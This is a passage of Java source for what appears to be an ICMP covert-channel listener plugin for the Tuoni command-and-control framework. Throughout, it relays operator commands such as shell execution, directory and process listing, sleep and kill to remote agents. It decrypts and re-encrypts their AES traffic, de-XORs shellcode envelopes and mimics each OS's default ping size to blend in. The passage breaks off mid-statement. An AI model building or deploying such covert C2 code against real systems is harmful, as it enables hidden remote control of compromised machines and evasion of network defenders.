            /* Shell execution commands: native parser reads raw UTF-8 */
            case TUONI_CMD_EXEC -> {
                yield ByteBuffer.wrap(stdout);
            }
            /* cd: parser ignores buffer, just calls commit() */
            case TUONI_CMD_CD -> {
                String text = new String(stdout, java.nio.charset.StandardCharsets.UTF_8);
                yield ByteBuffer.wrap(text.getBytes(java.nio.charset.StandardCharsets.UTF_8));
            }
            /* sleep, die: empty or minimal */
            case TUONI_CMD_SLEEP, TUONI_CMD_DIE -> {
                yield ByteBuffer.allocate(0);
            }
            /* ls: build structured Tuoni TLV from directory listing output.
             * Mac agents send pre-structured TLV (starts with 0x83 = SRV_LS_LISTING parent),
             * so pass through as-is. Only text-based agents need conversion. */
            case TUONI_CMD_LS -> {
                String basePath = nativeCommandPaths.remove(parsed.commandId);
                if (basePath == null) basePath = ".";
                if (stdout.length >= 5 && (stdout[0] & 0xFF) == 0x83) {
                    log.info("LS result is pre-structured TLV ({} bytes) — passing through", stdout.length);
                    yield ByteBuffer.wrap(stdout).order(ByteOrder.LITTLE_ENDIAN);
                }
                String text = new String(stdout, java.nio.charset.StandardCharsets.UTF_8);
                byte[] tlv;
                if (isWindows) {
                    tlv = buildTuoniLsResultWindows(text, basePath);
                } else {
                    tlv = buildTuoniLsResult(text, basePath);
                }
                yield ByteBuffer.wrap(tlv).order(ByteOrder.LITTLE_ENDIAN);
            }
            /* ps (process listing): build structured Tuoni TLV.
             * Mac agents send pre-structured TLV (starts with 0x81 = SRV_PS_ENTRY parent),
             * so pass through as-is. Only text-based agents need conversion. */
            case TUONI_CMD_PS_LIST -> {
                if (stdout.length >= 5 && (stdout[0] & 0xFF) == 0x81) {
                    log.info("PS result is pre-structured TLV ({} bytes) — passing through", stdout.length);
                    yield ByteBuffer.wrap(stdout).order(ByteOrder.LITTLE_ENDIAN);
                }
                String text = new String(stdout, java.nio.charset.StandardCharsets.UTF_8);
                byte[] tlv;
                if (isWindows) {
                    tlv = buildTuoniPsResultWindows(text);
                } else {
                    tlv = buildTuoniPsResult(text);
                }
                yield ByteBuffer.wrap(tlv).order(ByteOrder.LITTLE_ENDIAN);
            }
            /* Unknown type: pass raw bytes and hope for the best */
            default -> {
                log.warn("Unknown native type code {} — passing raw bytes", typeCode);
                yield ByteBuffer.wrap(stdout);
            }
        };
    }

    private boolean isWindowsAgent(IcmpSession session) {
        if (session == null || session.getAgent() == null) return false;
        AgentMetadata meta = session.getAgent().getLatestAgentMetadata();
        return meta != null && meta.os() == OperatingSystem.WINDOWS;
    }

    /**
     * Get the OS-native default ping data size for this session's agent.
     * Used to generate reply packets that match what the agent's OS would
     * naturally send with its default `ping` command.
     */
    private int getOsDefaultSize(IcmpSession session) {
        if (session == null || session.getAgent() == null)
            return PacketCodec.DEFAULT_LINUX_SIZE;
        AgentMetadata meta = session.getAgent().getLatestAgentMetadata();
        if (meta == null) return PacketCodec.DEFAULT_LINUX_SIZE;
        return switch (meta.os()) {
            case WINDOWS -> PacketCodec.DEFAULT_WINDOWS_SIZE;
            case MAC     -> PacketCodec.DEFAULT_MACOS_SIZE;
            case BSD     -> PacketCodec.DEFAULT_BSD_SIZE;
            default      -> PacketCodec.DEFAULT_LINUX_SIZE;
        };
    }

    /* ── Tuoni TLV result builders ─────────────────────────────── */

    /**
     * Build Tuoni TLV for ls result. Expected by native ls parser:
     *
     * Parser calls: root = e.v(buf); content = root.B(3); then reads
     * field(16)=basedir from content (NOT from root).
     *
     * Required structure (NO outer wrapper):
     * container(type=3) [directory content + basedir]
     *   container(type=1) [directory entry, repeated]
     *     field(type=1) = name (string)
     *     container(type=3) = subdirs (empty for non-recursive)
     *   container(type=2) [file entry, repeated]
     *     field(type=1) = name (string)
     *     field(type=2) = size (int64 LE)
     *     field(type=7) = mode (int32 LE, optional)
     *     field(type=8) = user (string, optional)
     *     field(type=9) = group (string, optional)
     *   field(type=16) = basedir (string) — INSIDE container(3)
     */
    private byte[] buildTuoniLsResult(String lsOutput, String basePath) {
        try {
            TlvBuilder root = new TlvBuilder();
            TlvBuilder content = new TlvBuilder();

            String[] lines = lsOutput.split("\n");
            for (String line : lines) {
                if (line.isEmpty() || line.startsWith("total ")) continue;

                /* Parse ls -la format:
                 * drwxr-xr-x  5 user group  160 May 17 12:00 dirname
                 * -rw-r--r--  1 user group 1234 May 17 12:00 filename
                 * lrwxr-xr-x  1 user group   11 May 17 12:00 link -> target
                 */
                String[] parts = line.split("\\s+", 9);
                if (parts.length < 9) continue;

                String perms = parts[0];
                String user = parts[2];
                String group = parts[3];
                long size = 0;
                try { size = Long.parseLong(parts[4]); } catch (NumberFormatException ignored) {}
                String name = parts[8];

                /* Handle symlinks: "name -> target" */
                int arrowIdx = name.indexOf(" -> ");
                if (arrowIdx >= 0) name = name.substring(0, arrowIdx);

                /* Skip . and .. */
                if (".".equals(name) || "..".equals(name)) continue;

                boolean isDir = perms.startsWith("d");
                int mode = parseUnixMode(perms);

                if (isDir) {
                    TlvBuilder dirEntry = new TlvBuilder();
                    dirEntry.putString(1, name);
                    /* Empty content container for non-recursive listing */
                    dirEntry.putContainer(3, new byte[0]);
                    content.putContainer(1, dirEntry.build());
                } else {
                    TlvBuilder fileEntry = new TlvBuilder();
                    fileEntry.putString(1, name);
                    fileEntry.putLong(2, size);
                    fileEntry.putInt(7, mode);
                    fileEntry.putString(8, user);
                    fileEntry.putString(9, group);
                    content.putContainer(2, fileEntry.build());
                }
            }

            /* basedir field(16) must be INSIDE the content container —
             * the LS parser calls root.B(3) and then reads field(16) from
             * the resulting node, not from the root. */
            content.putString(16, basePath);

            root.putContainer(3, content.build());

            /* Return root.build() directly — no outer container wrapper.
             * The LS parser calls e.v(buf).B(3) which expects container(3)
             * to be a top-level entry in the buffer. An extra wrapper would
             * make B(3) fail (root would only have container(1)). */
            return root.build();

        } catch (Exception e) {
            log.error("Failed to build ls TLV result", e);
            /* Fallback: return raw text */
            return lsOutput.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        }
    }

    /** Parse a Unix permission string like "drwxr-xr-x" into an octal mode int. */
    private static int parseUnixMode(String perms) {
        if (perms == null || perms.length() < 10) return 0;
        int mode = 0;
        /* Owner */
        if (perms.charAt(1) == 'r') mode |= 0400;
        if (perms.charAt(2) == 'w') mode |= 0200;
        if (perms.charAt(3) == 'x' || perms.charAt(3) == 's') mode |= 0100;
        /* Group */
        if (perms.charAt(4) == 'r') mode |= 040;
        if (perms.charAt(5) == 'w') mode |= 020;
        if (perms.charAt(6) == 'x' || perms.charAt(6) == 's') mode |= 010;
        /* Other */
        if (perms.charAt(7) == 'r') mode |= 04;
        if (perms.charAt(8) == 'w') mode |= 02;
        if (perms.charAt(9) == 'x' || perms.charAt(9) == 't') mode |= 01;
        /* File type bits */
        switch (perms.charAt(0)) {
            case 'd' -> mode |= 0040000;  // directory
            case 'l' -> mode |= 0120000;  // symlink
            case '-' -> mode |= 0100000;  // regular file
            case 'b' -> mode |= 0060000;  // block device
            case 'c' -> mode |= 0020000;  // char device
            case 'p' -> mode |= 0010000;  // FIFO
            case 's' -> mode |= 0140000;  // socket
        }
        return mode;
    }

    /**
     * Build Tuoni TLV for ps result. Expected by native ps parser (from bytecode):
     *
     * container(type=1) [process list wrapper]
     *   container(type=1) [process entry, repeated]
     *     field(1) = pid (int32)          — required
     *     field(2) = name (string)        — required
     *     field(3) = username (string)    — required
     *     field(4) = architecture (string) — required
     *     field(5) = integrity (string)   — required
     *     field(6) = ppid (int32)         — required
     *     field(7) = created (int32)      — optional
     *     field(8) = session (int32)      — optional
     */
    private byte[] buildTuoniPsResult(String psOutput) {
        try {
            TlvBuilder processList = new TlvBuilder();

            String[] lines = psOutput.split("\n");
            boolean headerSkipped = false;

            for (String line : lines) {
                if (line.isEmpty()) continue;
                /* Skip header line (starts with USER or UID or PID) */
                if (!headerSkipped) {
                    String trimmed = line.trim();
                    if (trimmed.startsWith("USER") || trimmed.startsWith("UID")
                            || trimmed.startsWith("PID") || trimmed.contains("%CPU")) {
                        headerSkipped = true;
                        continue;
                    }
                }

                /* Parse ps aux format:
                 * USER PID %CPU %MEM VSZ RSS TT STAT STARTED TIME COMMAND
                 * OR ps -ef format:
                 * UID PID PPID ... TIME CMD
                 */
                String[] parts = line.trim().split("\\s+", 11);
                if (parts.length < 2) continue;

                String user = parts[0];
                int pid = 0;
                try { pid = Integer.parseInt(parts[1]); } catch (NumberFormatException ignored) { continue; }

                /* Extract command name (last column) */
                String cmdName;
                if (parts.length >= 11) {
                    /* ps aux format - command is field 10 */
                    cmdName = parts[10];
                } else if (parts.length >= 8) {
                    cmdName = parts[parts.length - 1];
                } else {
                    cmdName = parts.length > 2 ? parts[parts.length - 1] : "?";
                }

                /* Extract just the binary name from full path */
                int lastSlash = cmdName.lastIndexOf('/');
                if (lastSlash >= 0 && lastSlash < cmdName.length() - 1) {
                    cmdName = cmdName.substring(lastSlash + 1);
                }

                /* Try to extract PPID (field 2 in ps -ef, not present in ps aux) */
                int ppid = 0;
                /* In ps aux, field 2 is %CPU, so PPID is not available.
                 * Just set to 0 since it's optional */

                TlvBuilder proc = new TlvBuilder();
                proc.putInt(1, pid);             // field 1: pid (int)
                proc.putString(2, cmdName);      // field 2: name (string)
                proc.putString(3, user);         // field 3: username (string)
                proc.putString(4, "");           // field 4: architecture (string, required but unknown)
                proc.putString(5, "");           // field 5: integrity (string, required but unknown)
                proc.putInt(6, ppid);            // field 6: ppid (int)
                processList.putContainer(1, proc.build());
            }

            /* Single container(1) wrapping all process entries.
             * The PS parser calls root_e.B(1).A(1) which expects exactly:
             *   container(1) → [container(1) per process → fields]
             * An extra outer wrapper would give 3 levels instead of 2,
             * causing the parser to iterate over the wrong level. */
            TlvBuilder root = new TlvBuilder();
            root.putContainer(1, processList.build());
            return root.build();

        } catch (Exception e) {
            log.error("Failed to build ps TLV result", e);
            return psOutput.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        }
    }

    /**
     * Build Tuoni TLV for ls result from Windows "dir /A /N" output.
     *
     * Windows dir /A /N format (simplified):
     *  Volume in drive C has no label.
     *  ...
     *  05/17/2026  12:00 PM    <DIR>          dirname
     *  05/17/2026  12:00 PM           1,234   filename.txt
     *  ...
     *               N File(s)  ...
     */
    private byte[] buildTuoniLsResultWindows(String dirOutput, String basePath) {
        try {
            TlvBuilder root = new TlvBuilder();
            TlvBuilder content = new TlvBuilder();

            String[] lines = dirOutput.split("\n");
            for (String line : lines) {
                String trimmed = line.trim();
                if (trimmed.isEmpty()) continue;
                /* Skip header/footer lines */
                if (trimmed.startsWith("Volume ") || trimmed.startsWith("Directory of")
                        || trimmed.contains("File(s)") || trimmed.contains("Dir(s)")
                        || trimmed.startsWith("Volume Serial")) continue;

                /* Parse Windows dir format:
                 * date       time     <DIR>|size   name
                 * e.g.: 05/17/2026  12:00 PM    <DIR>          subdir
                 * e.g.: 05/17/2026  12:00 PM           1,234   file.txt
                 */
                /* Find first column (date): look for pattern MM/DD/YYYY or YYYY-MM-DD */
                if (!trimmed.matches("^\\d{2}[/-]\\d{2}[/-]\\d{2,4}.*")) continue;

                boolean isDir = trimmed.contains("<DIR>");
                String name;
                long size = 0;

                if (isDir) {
                    /* Format: date time <DIR>  name */
                    int dirMarker = trimmed.indexOf("<DIR>");
                    name = trimmed.substring(dirMarker + 5).trim();
                } else {
                    /* Format: date time  size  name — size is before the filename */
                    /* Split by multiple spaces to find the fields */
                    String[] parts = trimmed.split("\\s{2,}");
                    if (parts.length < 3) continue;
                    name = parts[parts.length - 1].trim();
                    /* Size field is second-to-last, may contain commas */
                    String sizeStr = parts[parts.length - 2].trim().replace(",", "");
                    try { size = Long.parseLong(sizeStr); } catch (NumberFormatException ignored) {}
                }

                /* Skip . and .. */
                if (".".equals(name) || "..".equals(name)) continue;

                if (isDir) {
                    TlvBuilder dirEntry = new TlvBuilder();
                    dirEntry.putString(1, name);
                    dirEntry.putContainer(3, new byte[0]);
                    content.putContainer(1, dirEntry.build());
                } else {
                    TlvBuilder fileEntry = new TlvBuilder();
                    fileEntry.putString(1, name);
                    fileEntry.putLong(2, size);
                    content.putContainer(2, fileEntry.build());
                }
            }

            content.putString(16, basePath);
            root.putContainer(3, content.build());
            return root.build();

        } catch (Exception e) {
            log.error("Failed to build Windows ls TLV result", e);
            return dirOutput.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        }
    }

    /**
     * Build Tuoni TLV for ps result from Windows "tasklist /V /FO CSV" output.
     *
     * CSV format:
     * "Image Name","PID","Session Name","Session#","Mem Usage","Status","User Name","CPU Time","Window Title"
     * "System","4","Services","0","24 K","Running","NT AUTHORITY\SYSTEM","0:00:00","N/A"
     */
    private byte[] buildTuoniPsResultWindows(String tasklistOutput) {
        try {
            TlvBuilder processList = new TlvBuilder();

            String[] lines = tasklistOutput.split("\n");
            boolean headerSkipped = false;

            for (String line : lines) {
                String trimmed = line.trim();
                if (trimmed.isEmpty()) continue;
                /* Skip header */
                if (!headerSkipped) {
                    if (trimmed.startsWith("\"Image Name\"") || trimmed.startsWith("Image Name")) {
                        headerSkipped = true;
                        continue;
                    }
                }

                /* Parse CSV: split on "," (quoted CSV) */
                String[] fields = parseCsvLine(trimmed);
                if (fields.length < 3) continue;

                String imageName = fields[0];
                int pid = 0;
                try { pid = Integer.parseInt(fields[1].trim()); } catch (NumberFormatException ignored) { continue; }
                String user = fields.length > 6 ? fields[6] : "";

                TlvBuilder proc = new TlvBuilder();
                proc.putInt(1, pid);
                proc.putString(2, imageName);
                proc.putString(3, user);
                proc.putString(4, "");
                proc.putString(5, "");
                proc.putInt(6, 0); // ppid unavailable from tasklist
                processList.putContainer(1, proc.build());
            }

            TlvBuilder root = new TlvBuilder();
            root.putContainer(1, processList.build());
            return root.build();

        } catch (Exception e) {
            log.error("Failed to build Windows ps TLV result", e);
            return tasklistOutput.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        }
    }

    /** Simple CSV line parser — handles quoted fields with commas inside. */
    private static String[] parseCsvLine(String line) {
        java.util.List<String> fields = new java.util.ArrayList<>();
        boolean inQuotes = false;
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < line.length(); i++) {
            char c = line.charAt(i);
            if (c == '"') {
                inQuotes = !inQuotes;
            } else if (c == ',' && !inQuotes) {
                fields.add(sb.toString());
                sb.setLength(0);
            } else {
                sb.append(c);
            }
        }
        fields.add(sb.toString());
        return fields.toArray(new String[0]);
    }

    /**
     * Simple Tuoni TLV builder. Produces the binary format that Tuoni's
     * TLV parser (com.shelldot.tuoni.b.f) expects:
     * - Leaf: [type:1][len:4LE][value:len]
     * - Container: [type|0x80:1][len:4LE][children...]
     */
    private static class TlvBuilder {
        private byte[] buf = new byte[256];
        private int pos = 0;

        private void ensureCapacity(int extra) {
            while (pos + extra > buf.length) {
                buf = java.util.Arrays.copyOf(buf, buf.length * 2);
            }
        }

        void putField(int type, byte[] value) {
            ensureCapacity(5 + value.length);
            buf[pos++] = (byte) type;
            buf[pos++] = (byte) (value.length & 0xFF);
            buf[pos++] = (byte) ((value.length >> 8) & 0xFF);
            buf[pos++] = (byte) ((value.length >> 16) & 0xFF);
            buf[pos++] = (byte) ((value.length >> 24) & 0xFF);
            System.arraycopy(value, 0, buf, pos, value.length);
            pos += value.length;
        }

        void putString(int type, String value) {
            byte[] bytes = value.getBytes(java.nio.charset.StandardCharsets.UTF_8);
            putField(type, bytes);
        }

        void putInt(int type, int value) {
            byte[] bytes = ByteBuffer.allocate(4).order(ByteOrder.LITTLE_ENDIAN).putInt(value).array();
            putField(type, bytes);
        }

        void putLong(int type, long value) {
            byte[] bytes = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN).putLong(value).array();
            putField(type, bytes);
        }

        void putContainer(int type, byte[] children) {
            ensureCapacity(5 + children.length);
            buf[pos++] = (byte) (type | 0x80);  // container marker
            buf[pos++] = (byte) (children.length & 0xFF);
            buf[pos++] = (byte) ((children.length >> 8) & 0xFF);
            buf[pos++] = (byte) ((children.length >> 16) & 0xFF);
            buf[pos++] = (byte) ((children.length >> 24) & 0xFF);
            System.arraycopy(children, 0, buf, pos, children.length);
            pos += children.length;
        }

        byte[] build() {
            return java.util.Arrays.copyOf(buf, pos);
        }
    }

    private void handleHeartbeat(IcmpSession session, Consumer<byte[]> sendReply,
                                  int requestDataLen, byte[] originalRequestData) {
        notifyAgentCallback(session);
        int osDefault = getOsDefaultSize(session);
        byte[] ack = session.encodePacket(IcmpCovertPacket.MSG_ACK,
            IcmpCovertPacket.FLAG_SINGLE, (short) 0, null,
            requestDataLen, osDefault);
        sendReply.accept(ack);
    }

    private static final long CALLBACK_NOTIFY_INTERVAL_MS = 5_000;

    /**
     * Notify Tuoni that this agent has called back — keeps the "last" column fresh.
     *
     * setActive(true) marks the agent alive in memory but doesn't update lastCallbackTime
     * in the DB. submitSerializedRequest does update the timestamp but corrupts GCM keys.
     * Strategy: setActive every poll, submitSerializedRequest throttled to once per 20s
     * (with immediate key restoration).
     *
     * Non-GCM agents: skip submitSerializedRequest entirely to avoid corrupting
     * the CBC key. setActive(true) is sufficient — result submission (via
     * handleResultUnencrypted for Mac agents, or COM passthrough for COM agents)
     * already calls submitSerializedRequest when results arrive, updating the timestamp.
     */
    private void notifyAgentCallback(IcmpSession session) {
        Agent agent = session.getAgent();
        if (agent == null) return;

        try {
            agent.setActive(true);
        } catch (Exception e) {
            log.debug("setActive failed for {}: {}", session.getSessionKey(), e.getMessage());
        }

        long now = System.currentTimeMillis();
        if (now - session.getLastCallbackNotifyMs() < CALLBACK_NOTIFY_INTERVAL_MS) return;
        session.setLastCallbackNotifyMs(now);

        try {
            AgentMetadata meta = agent.getLatestAgentMetadata();
            byte[] savedKeyBytes = null;
            com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm savedAlg = null;
            if (meta.aesKey() != null && meta.aesKey().hasRemaining()) {
                ByteBuffer keyBuf = meta.aesKey().duplicate();
                keyBuf.rewind();
                savedKeyBytes = new byte[keyBuf.remaining()];
                keyBuf.get(savedKeyBytes);
                savedAlg = session.isGcmAgent()
                    ? com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_GCM
                    : com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_CBC;
            }

            var future = agent.submitSerializedRequest(meta, ByteBuffer.allocate(0));
            if (future != null) {
                try { future.get(5, java.util.concurrent.TimeUnit.SECONDS); }
                catch (Exception ignored) {}
            }

            if (savedKeyBytes != null) {
                restoreGcmKey(session, savedKeyBytes, savedAlg, meta);
            }
        } catch (Exception e) {
            log.debug("notifyAgentCallback submitSerializedRequest for {}: {}",
                session.getSessionKey(), e.getMessage());
        }
    }

    private void subscribeToCommands(IcmpSession session, Consumer<byte[]> sendReply) {
        Agent agent = session.getAgent();
        if (agent == null) return;

        agent.getCommandQueue().subscribe(new Flow.Subscriber<SerializedCommand>() {
            private Flow.Subscription subscription;

            @Override
            public void onSubscribe(Flow.Subscription subscription) {
                this.subscription = subscription;
                subscription.request(Long.MAX_VALUE);
            }

            @Override
            public void onNext(SerializedCommand command) {
                try {
                    ByteBuffer serialized = command.getSerializedBytes();
                    byte[] rawBytes = new byte[serialized.remaining()];
                    serialized.get(rawBytes);
                    int commandId = command.getCommandId();
                    log.info("Command received from queue: id={} len={} agent={} gcm={} hasAesKey={}",
                        commandId, rawBytes.length, session.getAgentGuid(),
                        session.isGcmAgent(), session.getTuoniAesKey() != null);

                    tryDetectSleepCommand(rawBytes, session);
                    tryDetectCdCommand(rawBytes, session);

                    if (session.isGcmAgent() && session.getTuoniAesKey() != null) {
                        rawBytes = convertCbcCommandToGcm(rawBytes, session.getTuoniAesKey(), commandId);
                    } else if (!session.isGcmAgent() && session.getTuoniAesKey() != null && session.isAgentOwnsKey()) {
                        /* COM agent with its own CBC key — pass encrypted 0x93 data through.
                         * The agent decrypts commands itself via its pipe handler.
                         * Do NOT decrypt here or the agent can't process the commands. */
                        log.info("COM passthrough: cmd={} ({} bytes, first=0x{}) for {}",
                            commandId, rawBytes.length,
                            rawBytes.length > 0 ? String.format("%02x", rawBytes[0] & 0xFF) : "??",
                            session.getAgentGuid());
                    } else if (!session.isGcmAgent() && session.getTuoniAesKey() != null) {
                        /* Listener-generated key (Mac/custom agent) — decrypt and deliver plaintext */
                        rawBytes = decryptCbcAndUnwrapForMac(rawBytes, session.getTuoniAesKey(), commandId);
                    } else if (!session.isGcmAgent()) {
                        rawBytes = unwrapSerializedRequestForMac(rawBytes, commandId);
                    } else {
                        log.warn("cmd={}: gcm={} but no AES key — passing raw bytes",
                            commandId, session.isGcmAgent());
                    }

                    /* Track native commands for result formatting (Mac/custom agents only).
                     * COM agents produce results in the format Tuoni already expects,
                     * so no tracking/reformatting is needed for them. */
                    if (!session.isGcmAgent() && !session.isAgentOwnsKey()
                            && rawBytes.length > 5 && (rawBytes[0] & 0xFF) == 0x83) {
                        int nativeType = extractNativeTypeCode(rawBytes);
                        if (nativeType >= 0) {
                            nativeCommandIds.put(commandId, nativeType);
                            log.info("Tracking native command: id={} typeCode={}", commandId, nativeType);
                            if (nativeType == TUONI_CMD_LS) {
                                String dir = extractNativeParamString(rawBytes);
                                if (dir != null) nativeCommandPaths.put(commandId, dir);
                            }
                        }
                    }

                    log.info("Queuing cmd={} ({} bytes) for {}", commandId, rawBytes.length, session.getAgentGuid());
                    session.enqueuePendingCommand(rawBytes);
                    command.setSendStatus(SendStatus.successful(Instant.now()));
                } catch (Exception e) {
                    log.error("Failed to queue command for agent {}", session.getAgentGuid(), e);
                    command.setSendStatus(SendStatus.failure(e, Instant.now(), false));
                }
            }

            @Override
            public void onError(Throwable throwable) {
                log.error("Command subscription error for {}", session.getAgentGuid(), throwable);
            }

            @Override
            public void onComplete() {
                log.info("Command subscription completed for {}", session.getAgentGuid());
            }
        });
    }

    /**
     * Try to decrypt an encrypted command and detect if it's a sleep command.
     * If detected, store the new beacon interval as a pending config update
     * so it can be sent to the shellcode as a CONFIG_UPDATE message.
     */
    private void tryDetectSleepCommand(byte[] encryptedCmd, IcmpSession session) {
        byte[] aesKey = session.getTuoniAesKey();
        if (aesKey == null) return;

        try {
            SerializedRequestParts parts = parseSerializedRequestTlv(encryptedCmd);
            if (parts == null) return;

            byte[] plaintext;
            if (parts.nonceLen == 16) {
                javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
                cipher.init(javax.crypto.Cipher.DECRYPT_MODE,
                    new javax.crypto.spec.SecretKeySpec(aesKey, "AES"),
                    new javax.crypto.spec.IvParameterSpec(parts.nonce));
                plaintext = cipher.doFinal(parts.ciphertext);
            } else if (parts.nonceLen == 12) {
                byte[] cipherAndTag = new byte[parts.ciphertextLen];
                System.arraycopy(parts.ciphertext, 0, cipherAndTag, 0, parts.ciphertextLen);
                javax.crypto.spec.GCMParameterSpec gcmSpec =
                    new javax.crypto.spec.GCMParameterSpec(128, parts.nonce);
                javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
                cipher.init(javax.crypto.Cipher.DECRYPT_MODE,
                    new javax.crypto.spec.SecretKeySpec(aesKey, "AES"), gcmSpec);
                plaintext = cipher.doFinal(cipherAndTag);
            } else {
                return;
            }

            TuoniParsedCommand parsed = parseTuoniCommand(plaintext);
            if (parsed != null && parsed.typeCode == TUONI_CMD_SLEEP) {
                int sleepMs = 0;
                if (parsed.cmdline != null && !parsed.cmdline.isEmpty()) {
                    try { sleepMs = Integer.parseInt(parsed.cmdline.trim()) * 1000; }
                    catch (NumberFormatException ignored) {}
                }
                if (sleepMs <= 0 && parsed.secondParam > 0) {
                    sleepMs = parsed.secondParam * 1000;
                }
                if (sleepMs > 0) {
                    session.setPendingBeaconUpdate(sleepMs, sleepMs);
                    log.info("Sleep command detected for {}: {}ms — queuing CONFIG_UPDATE",
                        session.getSessionKey(), sleepMs);
                }
            }
        } catch (Exception e) {
            log.debug("Sleep detection failed (non-fatal): {}", e.getMessage());
        }
    }

    private void tryDetectCdCommand(byte[] encryptedCmd, IcmpSession session) {
        byte[] aesKey = session.getTuoniAesKey();
        if (aesKey == null) return;

        try {
            SerializedRequestParts parts = parseSerializedRequestTlv(encryptedCmd);
            if (parts == null) return;

            byte[] plaintext;
            if (parts.nonceLen == 16) {
                javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
                cipher.init(javax.crypto.Cipher.DECRYPT_MODE,
                    new javax.crypto.spec.SecretKeySpec(aesKey, "AES"),
                    new javax.crypto.spec.IvParameterSpec(parts.nonce));
                plaintext = cipher.doFinal(parts.ciphertext);
            } else if (parts.nonceLen == 12) {
                byte[] cipherAndTag = new byte[parts.ciphertextLen];
                System.arraycopy(parts.ciphertext, 0, cipherAndTag, 0, parts.ciphertextLen);
                javax.crypto.spec.GCMParameterSpec gcmSpec =
                    new javax.crypto.spec.GCMParameterSpec(128, parts.nonce);
                javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
                cipher.init(javax.crypto.Cipher.DECRYPT_MODE,
                    new javax.crypto.spec.SecretKeySpec(aesKey, "AES"), gcmSpec);
                plaintext = cipher.doFinal(cipherAndTag);
            } else {
                return;
            }

            TuoniParsedCommand parsed = parseTuoniCommand(plaintext);
            if (parsed != null && parsed.typeCode == TUONI_CMD_CD) {
                String dir = parsed.cmdline;
                if (dir != null && !dir.isEmpty()) {
                    String guid = session.getAgentGuid().toString();
                    String currentDir = null;
                    if (session.getAgent() != null) {
                        AgentMetadata meta = session.getAgent().getLatestAgentMetadata();
                        if (meta != null) currentDir = meta.workingDir();
                    }
                    String resolved = resolveCdPath(currentDir, dir);
                    System.setProperty("icmp.cd.update." + guid, resolved);
                    log.info("CD command detected for {}: '{}' → '{}'",
                        session.getSessionKey(), dir, resolved);
                }
            }
        } catch (Exception e) {
            log.debug("CD detection failed (non-fatal): {}", e.getMessage());
        }
    }

    private static String resolveCdPath(String currentDir, String target) {
        if (target.length() >= 2 && target.charAt(1) == ':') return normalizePath(target);
        if (target.startsWith("/") || target.startsWith("\\")) return normalizePath(target);
        if (currentDir == null || currentDir.isEmpty()) return target;
        String sep = currentDir.contains("\\") ? "\\" : "/";
        String base = currentDir.endsWith(sep) ? currentDir : currentDir + sep;
        return normalizePath(base + target);
    }

    private static String normalizePath(String path) {
        boolean isWindows = path.contains("\\");
        String sep = isWindows ? "\\" : "/";
        String normalized = path.replace("\\", "/");
        String prefix = "";
        if (normalized.length() >= 2 && normalized.charAt(1) == ':') {
            prefix = normalized.substring(0, 2);
            normalized = normalized.substring(2);
        }
        String[] parts = normalized.split("/");
        List<String> stack = new ArrayList<>();
        for (String part : parts) {
            if (part.isEmpty() || part.equals(".")) continue;
            if (part.equals("..")) {
                if (!stack.isEmpty()) stack.remove(stack.size() - 1);
            } else {
                stack.add(part);
            }
        }
        String result = prefix + sep + String.join(sep, stack);
        return result;
    }

    /**
     * Re-encrypt a CBC-encrypted command as GCM for delivery to a GCM agent.
     *
     * After submitSerializedRequest corrupts a GCM agent's key to CBC, all subsequent
     * commands from Tuoni arrive CBC-encrypted (16-byte IV). The agent expects GCM
     * (12-byte nonce). This method transparently converts between the two.
     *
     * If the command is already GCM (12-byte nonce) or parsing fails, returns the
     * original bytes unchanged.
     */
    private byte[] decryptCbcAndUnwrapForMac(byte[] rawBytes, byte[] aesKey, int commandId) {
        try {
            SerializedRequestParts parts = parseSerializedRequestTlv(rawBytes);
            if (parts == null) {
                log.debug("Mac CBC decrypt: cmd={} not a 0x93 TLV, falling back to plain unwrap", commandId);
                return unwrapSerializedRequestForMac(rawBytes, commandId);
            }

            if (parts.nonceLen != 16) {
                log.info("Mac CBC decrypt: cmd={} nonce={} bytes (not CBC), falling back to plain unwrap",
                    commandId, parts.nonceLen);
                return unwrapSerializedRequestForMac(rawBytes, commandId);
            }

            javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
            cipher.init(javax.crypto.Cipher.DECRYPT_MODE,
                new javax.crypto.spec.SecretKeySpec(aesKey, "AES"),
                new javax.crypto.spec.IvParameterSpec(parts.nonce));
            byte[] plaintext = cipher.doFinal(parts.ciphertext, 0, parts.ciphertextLen);

            log.info("Mac CBC decrypt: cmd={} decrypted {} bytes → {} bytes plaintext",
                commandId, parts.ciphertextLen, plaintext.length);

            return unwrapShellcodeEnvelopeForMac(plaintext, commandId);
        } catch (Exception e) {
            log.warn("Mac CBC decrypt failed for cmd={}: {}", commandId, e.getMessage());
            return rawBytes;
        }
    }

    private byte[] unwrapShellcodeEnvelopeForMac(byte[] data, int commandId) {
        if (data == null || data.length < 5) return data;
        if ((data[0] & 0xFF) != 0x81) {
            log.info("Mac shellcode unwrap: cmd={} starts with 0x{} (not 0x81), passing {} bytes as-is",
                commandId, Integer.toHexString(data[0] & 0xFF), data.length);
            return data;
        }
        byte[] xordShellcode = extractTlvChild(data, 0x03);
        if (xordShellcode == null || xordShellcode.length < 5) {
            log.warn("Mac shellcode unwrap: cmd={} no child 0x03, passing 0x81 data ({} bytes)", commandId, data.length);
            return data;
        }
        byte xorKey = (byte) ((xordShellcode[0] & 0xFF) ^ 0x90);
        byte[] cmdRoot = new byte[xordShellcode.length];
        for (int i = 0; i < xordShellcode.length; i++)
            cmdRoot[i] = (byte) (xordShellcode[i] ^ xorKey);
        if ((cmdRoot[0] & 0xFF) != 0x90) {
            log.warn("Mac shellcode unwrap: cmd={} de-XOR result 0x{} not 0x90",
                commandId, Integer.toHexString(cmdRoot[0] & 0xFF));
            return data;
        }
        log.info("Mac shellcode unwrap: cmd={} extracted {} bytes TLV_CMD_ROOT (xorKey=0x{})",
